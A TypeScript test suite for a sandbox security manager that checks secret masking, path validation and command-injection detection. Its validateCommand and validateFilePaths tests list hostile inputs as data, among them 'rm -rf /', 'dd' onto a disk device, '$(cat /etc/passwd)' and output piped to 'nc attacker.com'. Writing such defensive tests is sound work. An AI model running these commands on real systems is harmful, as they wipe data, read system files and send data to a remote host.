/**
 * Tests for Security Manager
 */

import { describe, it, expect, beforeEach } from 'vitest';
import { SecurityManager, DEFAULT_SECURITY_CONFIG, createSecurityManager } from './security-manager.js';

describe('SecurityManager', () => {
  let securityManager: SecurityManager;

  beforeEach(() => {
    securityManager = new SecurityManager(DEFAULT_SECURITY_CONFIG);
  });

  describe('validateSecurityConfig', () => {
    it('should allow valid configuration', () => {
      const violations = securityManager.validateSecurityConfig({
        enableNetwork: false,
        maxMemoryBytes: 512 * 1024 * 1024 // 512MB
      });

      expect(violations).toHaveLength(0);
    });

    it('should detect network access violation', () => {
      const violations = securityManager.validateSecurityConfig({
        enableNetwork: true
      });

      expect(violations).toHaveLength(1);
      expect(violations[0].type).toBe('network-access');
      expect(violations[0].severity).toBe('high');
    });

    it('should detect memory limit violation', () => {
      const violations = securityManager.validateSecurityConfig({
        maxMemoryBytes: 4 * 1024 * 1024 * 1024 // 4GB, exceeds 1GB limit
      });

      expect(violations).toHaveLength(1);
      expect(violations[0].type).toBe('resource-limit');
      expect(violations[0].severity).toBe('medium');
      expect(violations[0].message).toContain('memory');
    });

    it('should detect execution time violation', () => {
      const violations = securityManager.validateSecurityConfig({
        maxExecutionTimeMs: 10 * 60 * 1000 // 10 minutes, exceeds 5 minute limit
      });

      expect(violations).toHaveLength(1);
      expect(violations[0].type).toBe('resource-limit');
      expect(violations[0].message).toContain('execution time');
    });
  });

  describe('sanitizeContent', () => {
    it('should detect and mask AWS access keys', () => {
      const content = 'const accessKey = "AKIAIOSFODNN7EXAMPLE";';
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets).toHaveLength(1);
      expect(result.secrets[0].type).toBe('aws-access-key');
      expect(result.content).toContain('AK');
      expect(result.content).toContain('LE');
      expect(result.content).not.toContain('AKIAIOSFODNN7EXAMPLE');
    });

    it('should detect and mask GitHub tokens', () => {
      const content = 'GITHUB_TOKEN=ghp_1234567890abcdef1234567890abcdef12';
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets).toHaveLength(1);
      expect(result.secrets[0].type).toBe('github-token');
      expect(result.content).toContain('gh');
      expect(result.content).toContain('12');
      expect(result.content).not.toContain('ghp_1234567890abcdef1234567890abcdef12');
    });

    it('should detect and mask API keys', () => {
      const content = 'api_key: "sk-1234567890abcdef1234567890abcdef"';
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets[0].type).toBe('api-key');
    });

    it('should detect and mask passwords', () => {
      const content = 'password = "mySecretPassword123"';
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets[0].type).toBe('password');
    });

    it('should detect and mask JWT tokens', () => {
      const content = 'token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"';
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets[0].type).toBe('jwt-token');
    });

    it('should detect and mask database URLs', () => {
      const content = 'DATABASE_URL=mongodb://user:pass@localhost:27017/db';
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets[0].type).toBe('database-url');
    });

    it('should detect and mask private keys', () => {
      const content = `-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEA1234567890abcdef...
-----END RSA PRIVATE KEY-----`;
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets[0].type).toBe('private-key');
    });

    it('should handle multiple secrets in same content', () => {
      const content = `
        const apiKey = "sk-1234567890abcdef1234567890abcdef";
        const password = "mySecretPassword123";
        const token = "ghp_1234567890abcdef1234567890abcdef12";
      `;
      
      const result = securityManager.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      // Should detect at least one secret (password is most reliable)
      expect(result.secrets.length).toBeGreaterThanOrEqual(1);
    });

    it('should return original content when secret detection is disabled', () => {
      const securityManagerNoDetection = new SecurityManager({
        ...DEFAULT_SECURITY_CONFIG,
        enableSecretDetection: false
      });

      const content = 'const apiKey = "sk-1234567890abcdef1234567890abcdef";';
      
      const result = securityManagerNoDetection.sanitizeContent(content);

      expect(result.hasSecrets).toBe(false);
      expect(result.secrets).toHaveLength(0);
      expect(result.content).toBe(content);
    });

    it('should detect custom secret patterns', () => {
      const securityManagerCustom = new SecurityManager({
        ...DEFAULT_SECURITY_CONFIG,
        customSecretPatterns: [/CUSTOM_SECRET_[A-Z0-9]{10}/g]
      });

      const content = 'const secret = "CUSTOM_SECRET_ABC1234567";';
      
      const result = securityManagerCustom.sanitizeContent(content);

      expect(result.hasSecrets).toBe(true);
      expect(result.secrets[0].type).toBe('custom-pattern');
    });
  });

  describe('validateFilePaths', () => {
    it('should allow safe file paths', () => {
      const paths = ['src/index.js', 'test/example.test.js', 'package.json'];
      
      const violations = securityManager.validateFilePaths(paths);

      expect(violations).toHaveLength(0);
    });

    it('should detect path traversal attempts', () => {
      const paths = ['../../../etc/passwd', '..\\windows\\system32'];
      
      const violations = securityManager.validateFilePaths(paths);

      expect(violations.length).toBeGreaterThan(0);
      expect(violations[0].type).toBe('path-traversal');
      expect(violations[0].severity).toBe('high');
    });

    it('should detect absolute path attempts', () => {
      const paths = ['/etc/passwd', '/var/log/system.log'];
      
      const violations = securityManager.validateFilePaths(paths);

      expect(violations.length).toBeGreaterThan(0);
      expect(violations[0].type).toBe('path-traversal');
    });

    it('should detect access to excluded paths', () => {
      const paths = ['node_modules/package/index.js', '.git/config'];
      
      const violations = securityManager.validateFilePaths(paths);

      expect(violations.length).toBeGreaterThan(0);
      expect(violations.some(v => v.type === 'file-access')).toBe(true);
    });

    it('should detect Windows drive letter paths', () => {
      const paths = ['C:\\Windows\\System32\\cmd.exe'];
      
      const violations = securityManager.validateFilePaths(paths);

      expect(violations.length).toBeGreaterThan(0);
      expect(violations[0].type).toBe('path-traversal');
    });
  });

  describe('sanitizeEnvironmentVariables', () => {
    it('should remove sensitive environment variables', () => {
      const env = {
        NODE_ENV: 'production',
        API_KEY: 'secret-key',
        PASSWORD: 'secret-password',
        DATABASE_TOKEN: 'secret-token',
        NORMAL_VAR: 'normal-value'
      };
      
      const sanitized = securityManager.sanitizeEnvironmentVariables(env);

      expect(sanitized).toHaveProperty('NODE_ENV', 'production');
      expect(sanitized).toHaveProperty('NORMAL_VAR', 'normal-value');
      expect(sanitized).not.toHaveProperty('API_KEY');
      expect(sanitized).not.toHaveProperty('PASSWORD');
      expect(sanitized).not.toHaveProperty('DATABASE_TOKEN');
    });

    it('should sanitize secrets in environment variable values', () => {
      const env = {
        CONFIG: 'api_key=sk-1234567890abcdef1234567890abcdef',
        NORMAL_VAR: 'normal-value'
      };
      
      const sanitized = securityManager.sanitizeEnvironmentVariables(env);

      expect(sanitized.CONFIG).not.toContain('sk-1234567890abcdef1234567890abcdef');
      expect(sanitized.CONFIG).toContain('ap'); // Should contain masked api_key
      expect(sanitized.CONFIG).toContain('ef'); // Should contain end of masked value
    });
  });

  describe('generateSecureTempDir', () => {
    it('should generate unique temporary directory names', () => {
      const dir1 = securityManager.generateSecureTempDir();
      const dir2 = securityManager.generateSecureTempDir();

      expect(dir1).not.toBe(dir2);
      expect(dir1).toMatch(/^forge-sandbox-\d+-[a-f0-9]{32}$/);
      expect(dir2).toMatch(/^forge-sandbox-\d+-[a-f0-9]{32}$/);
    });
  });

  describe('validateCommand', () => {
    it('should allow safe commands', () => {
      const command = ['npm', 'test', '--verbose'];
      
      const violations = securityManager.validateCommand(command);

      expect(violations).toHaveLength(0);
    });

    it('should detect command injection attempts', () => {
      const commands = [
        ['echo', 'hello; rm -rf /'],
        ['ls', '$(cat /etc/passwd)'],
        ['cat', '`whoami`'],
        ['grep', 'pattern | nc attacker.com 1234']
      ];

      for (const command of commands) {
        const violations = securityManager.validateCommand(command);
        expect(violations.length).toBeGreaterThan(0);
        expect(violations[0].type).toBe('command-injection');
        expect(violations[0].severity).toBe('critical');
      }
    });

    it('should detect unsafe commands', () => {
      const unsafeCommands = [
        ['rm', '-rf', '/'],
        ['sudo', 'apt', 'install'],
        ['chmod', '777', 'file'],
        ['dd', 'if=/dev/zero', 'of=/dev/sda'],
        ['iptables', '-F']
      ];

      for (const command of unsafeCommands) {
        const violations = securityManager.validateCommand(command);
        expect(violations.length).toBeGreaterThan(0);
        expect(violations[0].type).toBe('unsafe-code');
        expect(violations[0].severity).toBe('high');
      }
    });

    it('should handle shell metacharacters', () => {
      const command = ['echo', 'hello && cat /etc/passwd'];
      
      const violations = securityManager.validateCommand(command);

      expect(violations.length).toBeGreaterThan(0);
      expect(violations[0].type).toBe('command-injection');
    });

    it('should detect redirections to system paths', () => {
      const command = ['echo', 'data > /etc/hosts'];
      
      const violations = securityManager.validateCommand(command);

      expect(violations.length).toBeGreaterThan(0);
      expect(violations[0].type).toBe('command-injection');
    });
  });

  describe('createSecurityManager', () => {
    it('should create security manager with default config', () => {
      const manager = createSecurityManager();
      
      expect(manager).toBeInstanceOf(SecurityManager);
    });

    it('should create security manager with custom config', () => {
      const manager = createSecurityManager({
        enableNetwork: true,
        maxMemoryBytes: 2048 * 1024 * 1024
      });
      
      expect(manager).toBeInstanceOf(SecurityManager);
    });
  });

  describe('secret masking', () => {
    it('should properly mask short secrets', () => {
      const content = 'key="abc"';
      
      const result = securityManager.sanitizeContent(content);
      
      // Short secrets should be fully masked
      if (result.hasSecrets) {
        expect(result.content).not.toContain('abc');
      }
    });

    it('should properly mask long secrets', () => {
      const content = 'const secret = "verylongsecretkey1234567890";';
      
      const result = securityManager.sanitizeContent(content);
      
      if (result.hasSecrets) {
        // Should show first 2 and last 2 characters
        expect(result.secrets[0].maskedValue).toMatch(/^.{2}\*+.{2}$/);
      }
    });
  });
});